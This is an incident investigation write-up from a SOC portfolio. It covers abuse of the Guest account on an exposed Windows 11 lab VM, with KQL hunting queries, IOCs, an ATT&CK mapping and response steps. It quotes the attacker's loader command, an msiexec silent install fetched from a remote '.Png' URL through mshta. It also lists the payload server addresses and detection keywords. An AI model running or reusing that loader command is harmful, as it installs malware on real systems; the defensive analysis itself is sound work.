
# Threat Hunting: Guest Account Abuse on an Azure Windows 11 VM

**Paul Koumedzro** · SOC investigation portfolio project · Microsoft Defender for Endpoint and KQL

Investigated an internet-exposed Windows 11 VM in a simulated enterprise environment called cyber range where the built-in Guest account was used to install malicious services. I reconstructed the attack, identified the likely entry point, and turned the findings into fleet-wide hunting queries.

| Item | Detail |
| --- | --- |
| Severity | High |
| Outcome | Defender blocked the observed payload attempts; exposure still open at the time of the report (Nov 8, 2026) |
| Data analyzed | Three Defender for Endpoint exports of 10,000 rows each |
| Likely entry point | SMB session from `109.127.9.61` (inferred from timing) |
| Skills shown | Log triage, KQL, timeline correlation, IOC extraction, MITRE ATT&CK mapping, incident response planning |

## Contents

- [Scenario](#scenario)
- [Attack chain](#attack-chain)
- [Investigation](#investigation)
- [Fleet-wide hunting](#fleet-wide-hunting)
- [MITRE ATT&CK mapping](#mitre-attck-mapping)
- [Indicators of compromise](#indicators-of-compromise)
- [Response recommendations](#response-recommendations)
- [Lessons learned](#lessons-learned)

## Scenario

The host, `sadia-win-11`, accepted RDP, SSH, SMB and WinRM connections from the internet. On Nov 7 and 8, Guest, which is normally disabled and unprivileged, installed services named `AC00`, `AC01` and `AC06` that ran as LocalSystem. My questions were: what ran, how did the attacker get in, and did the payload succeed?

## Attack chain

```mermaid
flowchart LR
    A[Internet scanning] --> B[NTLM guessing over SMB]
    B -.inferred.-> C[Guest access]
    C --> D[LocalSystem service]
    D --> E[mshta + msiexec]
    E --> F[Blocked by Defender]
```

## Investigation

### Step 1: Scope the data and its limits

I worked from two `DeviceEvents` exports and one `DeviceNetworkEvents` export covering Nov 3 to Nov 8.

- Each export stopped at exactly 10,000 rows, so events may be missing.
- Network data was absent from Nov 5 until 8:19 PM on Nov 7, so the first attack has no network coverage.
- No logon events were provided, so the source and logon type of the Guest sessions are inferred.

### Step 2: Find the malicious services

I profiled event types, isolated the rare ones and reviewed parent processes and accounts. The service installs stood out because their image path was a command line instead of a program file.

Each service used `mshta.exe` to run inline VBScript, which looped through external servers and called:

```text
msiexec /i http://<ip>/3EBCE3A4.Png /Q
```

This is a silent installer download disguised as an image. Defender detected it as `Behavior:Win32/ScrpService.B` and `Trojan:Win32/Falabud.H`.

### Step 3: Correlate endpoint and network activity

I compared both datasets within 60 seconds of each malicious event. Times are as exported (time zone not stated).

| Nov 8 | Event |
| --- | --- |
| 1:38:32 AM | `91.92.215.44` connects over SMB; 152 NTLM exchanges follow |
| 1:57:42 AM | SMB connection accepted from `109.127.9.61` |
| 1:57:58 AM | Guest installs `AC01` |
| 1:59:29 AM | Guest installs `AC06` |
| 1:59:30 AM | Last network event from `109.127.9.61` |

The pattern is consistent with remote service creation over SMB, as used by PsExec-style tools. Confirming it would take Windows Security event 4624 and System event 7045.

### Step 4: Measure the attack surface

The host accepted 351 inbound connections from 305 public IP addresses.

| SSH (22) | RDP (3389) | SMB (445) | WinRM (5985) | NetBIOS (139) | WinRM alt (47001) | RPC (135) | Dynamic RPC |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 97 | 83 | 40 | 32 | 18 | 16 | 11 | 54 | 

### Step 5: Verify containment and rule out noise

The host's network data showed no matches for any of the six payload IPs or ports. This supports the conclusion that Defender stopped the loader before the download on Nov 8. It cannot show the same for Nov 7, where network data is missing.

I separated likely benign activity from the incident: encoded PowerShell that matched a Nessus scan, default WMI subscriptions, Azure virtual DVD mounts and onboarding scripts.

## Fleet-wide hunting

After the report, I ran its hunting queries over the last 60 days across the range. These results go beyond the single host and are leads that still need investigation.

### The same loader pattern on other hosts

```kusto
DeviceEvents
| where ActionType == "ServiceInstalled"
| where ProcessCommandLine has_any ("mshta", "vbscript:", "msiexec", "powershell")
| extend Svc = tostring(parse_json(AdditionalFields).ServiceName)
| project Timestamp, DeviceName, Svc, InitiatingProcessAccountName, ProcessCommandLine
```

The query returned 21 results. The visible rows show Guest installing AC-named services with `mshta.exe` command lines on three other hosts between Dec 7 and Dec 9. This suggests a wider campaign.

<img width="1358" height="720" alt="loader" src="https://github.com/user-attachments/assets/fd873d0b-5b3f-45de-a97c-e8b90a0def15" />


### Guest logons

```kusto
DeviceLogonEvents
| where AccountName =~ "guest"
| project Timestamp, DeviceName, ActionType, LogonType, RemoteIP, RemotePort
| order by Timestamp asc
```

This returned 3,712 events, including successful Guest network logons on an email server, which I would escalate.

<img width="1362" height="716" alt="guest" src="https://github.com/user-attachments/assets/099afb27-9cc2-41f2-aab4-1a559b5ab712" />


I pivoted on `193.143.1.73`, which had a failed Guest logon on a lab host. Defender rated it Suspicious (62/100) and linked it to 27 active alerts in 14 cases. It is a separate lead, not a confirmed part of this incident.

<img width="1407" height="845" alt="ip" src="https://github.com/user-attachments/assets/4ef6df74-2003-4cca-b7c5-b3f7d09e73c9" />


### NTLM guessing detection

```kusto
DeviceNetworkEvents
| where ActionType == "NetworkSignatureInspected"
| where tostring(parse_json(AdditionalFields).SignatureName) == "NTLM-Challenge"
| summarize Exchanges = count() by RemoteIP, bin(Timestamp, 10m)
| where Exchanges > 50
| order by Timestamp asc
```

The rule matched 1,448 ten-minute windows. The first visible matches are `10.0.0.8`, the suspected vulnerability scanner, so the rule needs a verified scanner allow-list before it becomes an alert.

<img width="1360" height="720" alt="ntlm" src="https://github.com/user-attachments/assets/c511e532-ca8e-4dcb-bb8e-a39a436e9204" />


### Payload infrastructure contact

```kusto
let ips = dynamic(["172.245.145.169","204.44.110.216","217.219.194.40",
  "103.124.106.194","45.58.184.12","45.144.174.174"]);
DeviceNetworkEvents
| where RemoteIP in (ips) or RemotePort in (16060,16933,11584,18413,10851,16544)
| project Timestamp, DeviceName, ActionType, RemoteIP, RemotePort, InitiatingProcessFileName
```

This returned 30 rows. The visible rows match on port number only, not on a payload IP, so they do not show contact with the attacker's servers. A better rule would require the IP and port pair.

<img width="1358" height="721" alt="payload" src="https://github.com/user-attachments/assets/85e61adf-f93c-4cd1-9cfc-af4c95975a3a" />


## MITRE ATT&CK mapping

| Technique | Evidence | Status |
| --- | --- | --- |
| T1595.001 Scanning IP blocks | Probing of exposed ports | Observed |
| T1110 Brute force | Repeated NTLM exchanges | Observed, outcome unknown |
| T1078.001 Default accounts | Guest used for installs | Observed |
| T1021.002 SMB admin shares | Session aligned with installs | Suspected |
| T1543.003 Windows service | `AC00`, `AC01`, `AC06` | Observed |
| T1218.005 Mshta | Inline VBScript | Observed, blocked |
| T1218.007 Msiexec | Remote installer command | Observed, blocked |
| T1105 Ingress tool transfer | Payload download command | Attempted |

## Indicators of compromise

| Type | Indicators |
| --- | --- |
| Payload servers | `172.245.145.169:16060`, `204.44.110.216:16933`, `217.219.194.40:11584`, `103.124.106.194:18413`, `45.58.184.12:10851`, `45.144.174.174:16544` |
| SMB sources | `109.127.9.61`, `91.92.215.44`, `27.72.149.7` |
| URL path | `/3EBCE3A4.Png` |
| Services | `AC00`, `AC01`, `AC06` |

IP reputation for these indicators was not validated as part of the original report.

## Response recommendations

1. Remove internet access to the administrative ports and use Azure Bastion, just-in-time access or a VPN.
2. Disable Guest and remove it from privileged groups.
3. Block the attacker and payload addresses, and isolate the host if it cannot be confirmed clean.
4. Collect logon and service events, remove leftover services and rotate passwords. Rebuild if persistence is found.
5. Alert on Guest activity, script-based service paths, public access to admin ports and high-volume NTLM exchanges.

## Lessons learned

- Endpoint protection stopped what network controls should have prevented.
- Correlating two data sources revealed an entry path that endpoint events alone did not show.
- A query hit is a lead, not proof. Scanner traffic and port-only matches need validation.
- Stating what the data cannot show is part of the finding.

